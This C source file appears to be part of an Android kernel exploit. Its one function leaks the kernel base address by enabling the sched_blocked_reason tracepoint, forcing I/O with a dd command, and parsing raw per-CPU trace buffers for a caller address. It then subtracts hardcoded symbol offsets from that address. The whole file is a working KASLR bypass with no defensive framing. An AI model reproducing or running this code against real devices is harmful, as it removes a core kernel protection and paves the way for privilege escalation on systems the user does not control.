#include "common.h"

static int tracefs_write_str(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  size_t len = strlen(s);
  ssize_t w = write(fd, s, len);
  close(fd);
  return w == (ssize_t)len;
}

int tracefs_leak_kernel_base(uint64_t *out) {
  if (!out) return 0;
  uint32_t event_id_want = (active_offsets && active_offsets->tracefs_event_id) ? active_offsets->tracefs_event_id : 106;
  
  /* 优先使用 offsets.h 中配置好的偏移量 (0xdb1a0 对应 worker_thread+0xa0) */
  uint64_t primary_off = (active_offsets && active_offsets->tracefs_caller_off) ? active_offsets->tracefs_caller_off : 0xdb1a0ULL;
  uint64_t candidates[] = { primary_off, 0xdb1a0ULL, 0x010b3848ULL };
  size_t num_candidates = sizeof(candidates) / sizeof(candidates[0]);

  if (!tracefs_write_str("/sys/kernel/tracing/tracing_on", "0")) return 0;
  if (!tracefs_write_str("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "1")) return 0;
  if (!tracefs_write_str("/sys/kernel/tracing/tracing_on", "1")) return 0;
  int tfd = open("/sys/kernel/tracing/trace", O_WRONLY | O_TRUNC | O_CLOEXEC);
  if (tfd >= 0) close(tfd);
  system("sync; dd if=/dev/zero of=/data/local/tmp/.t bs=4k count=256 conv=fsync 2>/dev/null; rm -f /data/local/tmp/.t");
  usleep(200000);
  tracefs_write_str("/sys/kernel/tracing/tracing_on", "0");

  int found = 0;
  uint64_t result = 0;
  long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
  for (int cpu = 0; cpu < ncpu && !found; cpu++) {
    char path[128];
    snprintf(path, sizeof(path), "/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) continue;
    unsigned char buf[4096];
    ssize_t n;
    while (!found && (n = read(fd, buf, sizeof(buf))) > 0) {
      if (n < 0x14) continue;
      uint64_t commit = *(uint64_t *)(buf + 8) & 0xfff;
      uint64_t end = commit + 0x10;
      if (end > (uint64_t)n) end = (uint64_t)n;
      if (commit < 4) continue;
      size_t hdr = 0x10, pay = 0x14;
      while (pay <= end) {
        uint32_t type_len = *(uint32_t *)(buf + hdr) & 0x1f;
        if (type_len == 0) hdr = pay;
        else if (type_len == 0x1f) hdr += 0xc;
        else if (type_len == 0x1e) hdr += 8;
        else {
          size_t rec_end = pay + (size_t)type_len * 4;
          if (type_len > 0x1c || rec_end > end) break;
          hdr = rec_end;
          if (type_len >= 6) {
            uint16_t event_id = *(uint16_t *)(buf + pay);
            if (event_id == event_id_want) {
              uint64_t caller = *(uint64_t *)(buf + pay + 0x10);
              if (caller >= 0xffff000000000000ULL) {
                for (size_t i = 0; i < num_candidates; i++) {
                  uint64_t base = caller - candidates[i];
                  if (base >= KIMAGE_TEXT_BASE && (base & 0xffff) == 0) {
                    pr_info("tracefs leak: caller=%016llx (off=0x%llx) -> exact base=%016llx\n",
                            (unsigned long long)caller, (unsigned long long)candidates[i], (unsigned long long)base);
                    result = base;
                    found = 1;
                    break;
                  }
                }
                if (!found) {
                  pr_info("tracefs seen unmatched caller=%016llx\n", (unsigned long long)caller);
                }
              }
            }
          }
        }
        pay = hdr + 4;
      }
    }
    close(fd);
  }
  tracefs_write_str("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "0");
  if (!found) {
    pr_warning("tracefs leak: no sched_blocked_reason record on any cpu\n");
    return 0;
  }
  *out = result;
  return 1;
}
